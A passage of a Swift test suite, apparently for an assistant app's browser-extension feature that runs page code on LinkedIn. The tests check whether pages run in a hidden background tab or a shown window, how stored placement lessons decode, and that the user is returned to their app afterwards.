        #expect(KitPageCodeRules.placementLesson(backgroundResult: withTheHelper, shownResult: shownWithMore) == .needsShowingEvenWithTheHelper)
        #expect(KitPageCodeRules.placementLesson(backgroundResult: withTheHelper, shownResult: withTheHelper) == nil)
    }

    @Test func aMisreadPageCountIsNeverLearntAsWorksInBackground() async throws {
        // More loaded than the page shows: the number read wasn't the list's count, so it tells nothing.
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [["count": 32, "complete": true, "shownCount": 31]]) == .unknown)
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [
            ["count": 31, "complete": true, "shownCount": 31], ["count": 12, "complete": true, "shownCount": 3],
        ]) == .unknown)

        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForVisibilityHelper
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        func runInvitations(code: String = "return 1;") async -> KitCommandResult {
            await runner.run(
                code: code, of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
                reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
            )
        }

        // Two background runs that each reached "their" page count but don't agree: one count was misread, so the
        // page is shown apart to compare, as without the helper, and that run decides.
        channel.queuedAnswers = [
            Self.listAnswerWithTheHelper(count: 31, shownCount: 31),
            Self.listAnswerWithTheHelper(count: 20, shownCount: 20),
            Self.hiddenListAnswer(count: 40, loadedWhileHidden: false),
        ]
        let disagreeing = await runInvitations()
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, false, true])
        #expect(disagreeing.standardOutput == "{\"count\":40}")
        #expect(disagreeing.pagePlacementLesson == .needsShowingEvenWithTheHelper)

        // Code that may not run twice gets one background run and learns nothing from it.
        channel.queuedAnswers = [Self.listAnswerWithTheHelper(count: 31, shownCount: 31)]
        let pressing = await runInvitations(code: "document.querySelector('form').requestSubmit(); return 1;")
        #expect(channel.openTabRequests.count == 4)
        #expect(pressing.standardOutput == "{\"count\":31}")
        #expect(pressing.pagePlacementLesson == nil)
    }

    @Test func anOldLessonWhoseHelperRunCantTellIsComparedShownApart() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForVisibilityHelper
        library.recordPagePlacementLesson(.needsShowing, of: Self.reference)
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        // With the helper, the code read its page without loading a list: nothing says whether it got everything, so
        // the old lesson is settled by a run shown apart instead of staying unresolved.
        channel.queuedAnswers = [
            .success(["resultJSON": "{\"count\":31}", "visibilityHelper": true]),
            Self.hiddenListAnswer(count: 31, loadedWhileHidden: false),
        ]
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, true])
        #expect(library.pagePlacement(of: Self.reference) == .backgroundConfirmed)
    }

    @Test func aFailedRunHadTheHelperOnlyWhenTheExtensionSaidSo() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForVisibilityHelper
        channel.shownApartWindowBounds = Self.smallWindowBounds
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        // A failed background run brings no answer: it isn't taken to have had the helper, so no window is lifted
        // for it and what the shown run teaches is the lesson learnt without the helper.
        channel.queuedAnswers = [
            .failure(BrowserExtensionBridgeError.extensionReported("the page code failed: button is null")),
            Self.hiddenListAnswer(count: 31, loadedWhileHidden: false),
        ]
        let result = await runner.run(
            code: "return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
        )
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, true])
        #expect(channel.raiseRequests.isEmpty)
        #expect(result.pagePlacementLesson == .needsShowing)
    }

    @Test func oldLessonsStillDecode() throws {
        let storedStats = #"""
            {"accept-invitations":{"pagePlacementLesson":"needsShowing","successfulRuns":3},
             "list-jobs":{"pagePlacementLesson":"worksInBackground"},
             "list-messages":{"pagePlacementLesson":"needsShowingEvenWithTheHelper"}}
            """#
        let decodedStats = try JSONDecoder().decode([String: KitCommandRunStats].self, from: Data(storedStats.utf8))
        #expect(decodedStats["accept-invitations"]?.pagePlacementLesson == .needsShowing)
        #expect(decodedStats["accept-invitations"]?.successfulRuns == 3)
        #expect(decodedStats["list-jobs"]?.pagePlacementLesson == .worksInBackground)
        #expect(decodedStats["list-messages"]?.pagePlacementLesson == .needsShowingEvenWithTheHelper)
        // What's on disk never changes meaning by a rename.
        #expect(KitPagePlacementLesson.needsShowing.rawValue == "needsShowing")
        #expect(KitPagePlacementLesson.worksInBackground.rawValue == "worksInBackground")

        // Where each sends the command's page.
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        library.recordPagePlacementLesson(.needsShowing, of: Self.reference)
        #expect(library.pagePlacement(of: Self.reference) == .shownApartUntilTriedWithTheHelper)
        library.recordPagePlacementLesson(.needsShowingEvenWithTheHelper, of: Self.reference)
        #expect(library.pagePlacement(of: Self.reference) == .shownApart)
        library.recordPagePlacementLesson(.worksInBackground, of: Self.reference)
        #expect(library.pagePlacement(of: Self.reference) == .backgroundConfirmed)
        library.recordPagePlacementLesson(nil, of: Self.reference)
        #expect(library.pagePlacement(of: Self.reference) == .background)
    }

    @Test func aShownRunThatGotLessLeavesTheBackgroundsResult() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        // Its window ended up behind the user's: it got less than the background.
        channel.queuedAnswers = [Self.unfinishedHiddenListAnswer(count: 20), Self.unfinishedHiddenListAnswer(count: 10)]
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(
            code: "return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
        )
        #expect(result.standardOutput == "{\"count\":20}")
        #expect(result.loadedWhileHidden)
        #expect(result.pagePlacementLesson == nil)

        // Shown, it got more: that's the one kept.
        channel.queuedAnswers = [Self.unfinishedHiddenListAnswer(count: 10), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        let shownBetterResult = await runner.run(
            code: "return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
        )
        #expect(shownBetterResult.standardOutput == "{\"count\":31}")
        #expect(shownBetterResult.pagePlacementLesson == .needsShowing)

        let backgroundFailed = KitCommandResult(outcome: .failed, summary: "no")
        let shownDone = KitCommandResult(outcome: .done, summary: "", standardOutput: "[1]")
        #expect(KitPageCodeRules.betterResult(backgroundResult: backgroundFailed, shownResult: shownDone) == shownDone)
        #expect(KitPageCodeRules.betterResult(backgroundResult: shownDone, shownResult: backgroundFailed) == shownDone)
    }

    @Test func aPageTheUserSaidYesToSeeingIsShownInFrontAndTheyAreBroughtBack() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        // The user is in elfhub's chat.
        channel.frontmostProcessIdentifier = 999
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        var reportedActivities: [SavedKitActivity] = []
        let tool = KitTool(
            library: library, runner: runner, auditor: nil, learnsCommandsAutomatically: true,
            isActionModeEnabled: { true }, hasAccessibilityPermission: { false }, screenWork: nil,
            reportKitActivity: { reportedActivities.append($0) },
            requestRepair: { _ in true }
        )
        let outcome = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations","show_page":true}"#, context: toolContext)
        #expect(!outcome.isFailure)
        #expect(outcome.resultText.contains("{\"count\":31}"))
        // One run, in the small window put in front, with the browser; closed after, and the user back in elfhub.
        #expect(channel.sentRequestTypes == ["openTab", "runPageCode", "closeTab"])
        #expect(channel.openTabRequests.first?["shownApart"] as? Bool == true)
        #expect(channel.openTabRequests.first?["takesFocus"] as? Bool == true)
        #expect(channel.broughtToFront == ["com.google.Chrome"])
        #expect(channel.broughtBack == [999])
        #expect(channel.openedAddresses.isEmpty)
        #expect(reportedActivities.last?.progressLines.first == "shown in front for the run, as the user agreed, then back to what they were in")
        // Nothing to learn from one run.
        #expect(library.pagePlacement(of: Self.reference) == .background)

        // Without show_page, nothing takes focus.
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations","show_page":"true"}"#, context: toolContext)
        #expect(channel.openTabRequests.last?["takesFocus"] as? Bool == false)
        #expect(channel.broughtBack == [999])
        #expect(KitTool.parsedArguments(#"{"command":"a/b","show_page":true}"#).showsPage)
        #expect(!KitTool.parsedArguments(#"{"command":"a/b","show_page":1}"#).showsPage)
        #expect(!KitTool.parsedArguments(#"{"command":"a/b"}"#).showsPage)
    }

    @Test func anOlderExtensionDoesntShowThePageInFront() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = "1.8.0"
        channel.frontmostProcessIdentifier = 999
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(
            code: "return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], showsPageInFront: true, stopSignal: KitRunStopSignal()
        )
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("older version (1.8.0)"))
        #expect(channel.openTabRequests.isEmpty)
        #expect(channel.broughtToFront.isEmpty)
        #expect(channel.broughtBack.isEmpty)
    }

    @Test func anEarlierFrontLessonReadsAsNothingLearntAndKeepsTheRunCounts() throws {
        let storedStats = #"{"list-pending-invitations":{"failedRuns":6,"pagePlacementLesson":"needsFront","successfulRuns":14}}"#
        let decodedStats = try JSONDecoder().decode([String: KitCommandRunStats].self, from: Data(storedStats.utf8))
        let commandStats = try #require(decodedStats["list-pending-invitations"])
        #expect(commandStats.pagePlacementLesson == nil)
        #expect(commandStats.successfulRuns == 14)
        #expect(commandStats.failedRuns == 6)
        let roundTripped = try JSONDecoder().decode(KitCommandRunStats.self, from: JSONEncoder().encode(KitCommandRunStats(pagePlacementLesson: .needsShowing)))
        #expect(roundTripped.pagePlacementLesson == .needsShowing)
    }
}
